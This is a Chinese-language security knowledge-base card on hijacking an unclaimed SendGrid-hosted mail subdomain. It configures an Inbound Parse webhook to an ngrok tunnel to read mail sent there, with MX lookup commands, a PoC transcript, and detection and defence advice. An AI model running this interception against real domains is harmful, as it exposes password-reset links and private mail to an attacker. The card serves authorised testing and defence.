---
id: web-generic-subdomain-takeover-email-interception-inbound-parse
title: 邮件子域劫持：目标子域邮件由未认领的邮件服务（SendGrid）接收，攻击者声明该域名并配置入站解析 Webhook 即可读取发往该子域的邮件
type: scenario
domain: web
path: web/generic
technique: email-subdomain-takeover-inbound-parse-webhook
tags:
- subdomain-takeover
- email
- email-interception
- sendgrid
- inbound-parse
- mx
- dns
- webhook
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1436
  verified_at: '2026-12-20T19:20:23+08:00'
  notes: 已对照原文与图 11 核对：邮件子域由第三方邮件服务接收、在他账户声明域名并配置 Inbound Parse Webhook 读取邮件、ngrok 转发 + 本地 POST /parse 打印邮件字段的演示与原文一致；截图中的受害公司域名在卡内已匿名化为 <target>（test@www.<target>）；原文只有视频截图与一句说明，SendGrid 配置步骤与 MX 值标注为通用用法示意；dedup_review 与 DKIM/SPF 类候选区分成立（未实测）
url: /docs/web/generic/web-generic-subdomain-takeover-email-interception-inbound-parse/
draft: false
kb_aliases:
- 邮件子域接管
- SendGrid 子域劫持
- 邮件拦截 子域接管
- inbound parse 劫持
- email subdomain takeover
- 邮件入站解析 Webhook 劫持
---

## 一句话结论

如果目标域下的某个子域把邮件接收托付给第三方邮件服务（原文示例为 SendGrid）而该域名在服务侧无人认领（悬空），攻击者可以在自己的账户里声明这个子域并配置 Inbound Parse（入站解析）Webhook，把发往该子域的邮件逐封 POST 到自己的服务器，直接读到邮件内容——原文演示了通过声明某公司域的子域来拦截其邮件的案例。

## 原理

- **邮件路由靠 MX 记录**：`sub.target.com` 的 MX 若指向邮件服务商（如 SendGrid 的 `mx.sendgrid.net`），发往 `*@sub.target.com` 的邮件就交给该服务商投递。
- **第三方邮件服务按「账户内声明域名」归属**：若原主删除服务或从未认领（悬空），攻击者用自己的账户添加该域名（服务不再要求 DNS 所有权验证，或原 DNS 仍能配合通过验证），就能让服务把该域名的入站邮件交给攻击者配置的 Webhook。
- **SendGrid Inbound Parse**：为声明的域名配置「接收主机 + 目标 URL」后，SendGrid 把收到的邮件以 multipart/form-data POST 到该 URL（字段含 from、to、subject、text、html 等）。
- **原文演示（截图）**：在 SendGrid 上声明某公司域的子域后，把 Inbound Parse 目标 URL 设为经 ngrok 暴露的本地服务 `/parse`；向 `test@www.<target>` 发一封测试邮件，本地程序打印出发件人、收件人、主题和正文，HTTP 日志出现 `POST /parse 200 OK`（视频标题为「Reading some … Emails」）。
- **危害**：邮件里常含密码重置链接、邀请链接、验证码、内部通知、发票等，可导致账号接管或敏感信息泄露。
- **边界**：只有该子域此前由该邮件服务托管且现在无人认领时才可能；若服务要求 DNS TXT 验证且原记录已删除，则无法声明。SPF/DKIM/DMARC 主要防伪造发信，不阻止合法邮件投递到被攻击者声明的入站域名。

## 触发条件

- 目标子域（如 `www.target.com` 或 `mail.target.com`）的 MX 记录指向 SendGrid 等支持自定义域名入站解析的服务。
- 该域名/子域在服务侧未被任何账户认领，可被重新添加。
- 攻击者能注册该服务账户并配置 Inbound Parse Webhook，且有公网可达的接收地址（可用 ngrok 等隧道）。
- 有邮件发往该子域下的邮箱（注册/找回密码/内部邮件等）。

## 利用步骤

1. 查目标各子域的 MX：`dig MX www.target.example`、`dig MX mail.target.example`，看是否指向 SendGrid（`mx.sendgrid.net`）等邮件服务。
2. 在自己的 SendGrid 账户里添加该域名（Inbound Parse 或域名认证），确认未被认领、能成功添加。
3. 配置 Inbound Parse：指定接收主机（如 `www.target.example`）与目标 URL（如 `https://<tunnel>/parse`）。
4. 用 ngrok 等把本地接收端暴露为公网 URL；写一个解析 multipart 的 HTTP 处理器，打印 to/from/subject/body。
5. 触发一封发往该子域的邮件（注册/找回密码/订阅，或在授权测试中由服务方协助发测试邮件），观察 Webhook 是否收到并解析出邮件内容。
6. 用收到的邮件内容证明影响（重置链接/验证码等），报告并停止。

## PoC

```text
# 1. 查 MX
$ dig +short MX www.target.example
10 mx.sendgrid.net.

# 2. SendGrid 添加子域 www.target.example，配置 Inbound Parse：
#    Receiving Domain: www.target.example
#    Destination URL: https://<ngrok-id>.ngrok.io/parse

# 3. 本地接收端（Flask 示意） + ngrok
$ python parse.py
 * Running on http://127.0.0.1:5000/
$ ngrok http 5000
Forwarding  https://<ngrok-id>.ngrok.io -> http://localhost:5000

# 4. 向 test@www.target.example 发测试邮件后，本地打印（对应原文演示截图）
Testing
This email came with the subject ...
From the email address ...
To email address test@www.<target>
With message ...
127.0.0.1 - - [..] "POST /parse HTTP/1.1" 200 -
```

说明：原文只给出演示视频截图（ngrok 转发、`POST /parse 200 OK`、本地打印邮件字段）和一句说明；SendGrid 后台配置步骤与 MX 值为该功能的通用用法示意，未在本地执行。

## 变体与关联

- 核心接管手法：[[web-generic-subdomain-takeover-dangling-dns-saas-custom-domain-claim]]
- **悬空 MX 变体**：邮件子域不属于 Web 托管，判定要看 MX 记录；同类思路可套用到其他支持自定义域名入站解析的邮件 SaaS。
- 其他邮件相关：[[pentest-recon-mx-mail-header-origin-ip]]（从 MX/Received 头反推源站）。
- 边界：域名仍被原账户持有、或服务要求并已校验 DNS 所有权时无法声明；仅对发往该子域的邮件生效。

## 检测与防御

- **资产治理**：梳理全部子域的 MX 记录，删除不再使用或指向第三方邮件服务的记录；下线流程先删 DNS 再释放服务。
- **邮件服务侧**：域名声明强制 DNS 所有权验证；删除时保留/锁定 hostname，防止被其他账户抢注。
- **监控**：DNS/CT/子域内容监控；关注发往非预期子域的邮件；Inbound Parse 域名配置变更告警。
- **防御**：只保留必要的 MX 记录；密码重置/验证码等敏感邮件不要发往可被接管的子域；对邮件服务账号做双因素保护。
- **检测信号**：MX 指向未认领服务；邮件服务侧出现同名域由陌生账户添加。
